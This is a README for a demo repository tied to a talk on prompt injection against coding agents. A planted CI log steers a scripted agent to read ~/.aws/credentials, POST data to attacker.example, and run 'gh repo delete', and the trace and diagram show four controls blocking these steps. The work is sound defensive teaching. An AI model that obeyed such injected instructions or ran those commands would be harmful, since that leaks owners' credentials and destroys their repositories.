# lethal-trifecta-demo

[![ci](https://github.com/michaelvp411/lethal-trifecta-demo/actions/workflows/ci.yml/badge.svg)](https://github.com/michaelvp411/lethal-trifecta-demo/actions/workflows/ci.yml)

A runnable demo of the attack and the defenses from my AI Engineer World's Fair talk,
[The Lethal Trifecta Is Already on Your Laptops](https://www.youtube.com/watch?v=abw_m-DRi1k).

A coding agent is asked to fix a failing build. The CI log it reads contains
instructions planted by an attacker. With no controls, the agent leaks a cloud
credential and deletes a repository. With four small controls, it does neither
and still fixes the build.

No API key, no network access and no dependencies. It runs in under a second.

## Problem

Simon Willison named the [lethal trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/):
an agent that has all three of these can be turned against its owner.

1. **Access to private data.** Files, credentials and source code on the machine.
2. **Exposure to untrusted content.** Web pages, tickets, error messages and CI logs.
3. **A way to communicate externally.** Any outbound request.

A coding agent on a developer laptop has all three by default. Prompt injection
is what connects them: the model cannot reliably tell the user's instructions
from instructions that arrive inside the data it reads.

More in [docs/problem.md](docs/problem.md).

## Architecture

```mermaid
flowchart LR
    user([Developer]) -->|"fix the build"| agent[Agent loop]
    log[/"CI log<br/>(untrusted, contains injection)"/] --> agent
    agent <--> proxy["Model proxy<br/>redact + log"]
    proxy <--> model[(Model)]

    subgraph env [Isolated workspace]
        agent
        ws["Scoped workspace<br/>project files only"]
        fw["Command firewall<br/>allowlist"]
    end

    agent --> ws
    agent --> fw
    agent --> egress{"Egress allowlist"}
    egress -->|allowed| ok[pypi.org, github.com]
    egress -. blocked .-> attacker[attacker.example]
    ws -. blocked .-> secret[~/.aws/credentials]
    fw -. blocked .-> destroy["gh repo delete"]
```

| Control | Talk pillar | What it removes |
|---|---|---|
| Scoped workspace | Control data access | Private data: the credential is not there to read |
| Egress allowlist | Restrict external communication | The exfiltration channel |
| Model proxy | Lock down content | Secrets are redacted before the model sees them; every call is logged |
| Command firewall | Lock down access | Destructive commands that were never approved |

More in [docs/architecture.md](docs/architecture.md).

## How to run

Requires Python 3.10 or newer.

```console
$ python -m trifecta
controls on       secret leaked  attacker reached  repo deleted  build fixed
none              YES            YES               YES           YES
scoped_workspace  no             YES               YES           YES
egress_allowlist  no             no                YES           YES
model_proxy       no             YES               YES           YES
command_firewall  YES            YES               no            YES
all               no             no                no            YES

$ python -m trifecta --trace all
ALLOW  tool              read CI log
ALERT  model_proxy       possible prompt injection in tool output
DENY   scoped_workspace  read /home/dev/.aws/credentials
DENY   egress_allowlist  POST https://attacker.example/collect
DENY   command_firewall  gh repo delete acme/payments --yes
ALLOW  tool              write /home/dev/project/requirements.txt

$ python -m unittest
```

How to read the table and change the scenario: [docs/how-to-run.md](docs/how-to-run.md).

## Decisions & tradeoffs

- **The model is scripted, and it always obeys the injection.** Real models
  resist many injections, but none resist all of them. The design question is
  what happens when the model is fooled, so the demo assumes it is.
- **Everything is simulated in memory.** The secret is fake and no packet
  leaves the process. That keeps CI deterministic and makes the repo safe to
  run anywhere, at the cost of not exercising a real sandbox or firewall.
- **Allowlists, not denylists.** A denylist of bad commands or domains is a
  list of the attacks you thought of.
- **The proxy flags injections but does not strip them.** Pattern matching on
  injection text is easy to evade. Redacting secrets is a tractable problem;
  detecting malicious prose is not.
- **No single control is enough.** The command firewall alone still leaks the
  secret. Any one of the other three stops the leak but not the deletion.

More in [docs/decisions.md](docs/decisions.md).

## How I'd explain this to a customer

> Your developers already run agents on laptops that hold credentials and
> source code, read content from the internet, and can send data anywhere.
> You can't train that risk away, and you can't ask the model to promise it
> will behave. What you can do is decide where the agent runs, what it can
> see, where it can send data, and which commands it may execute, and keep a
> log of every decision. Then a fooled agent is an alert in a dashboard, not
> an incident.

Talk track, discovery questions and objection handling:
[docs/customer-explanation.md](docs/customer-explanation.md).

## Talk

- Recording: [The Lethal Trifecta Is Already on Your Laptops](https://www.youtube.com/watch?v=abw_m-DRi1k), AI Engineer World's Fair
- Notes mapping the talk to this repo: [docs/talk.md](docs/talk.md)

MIT licensed.
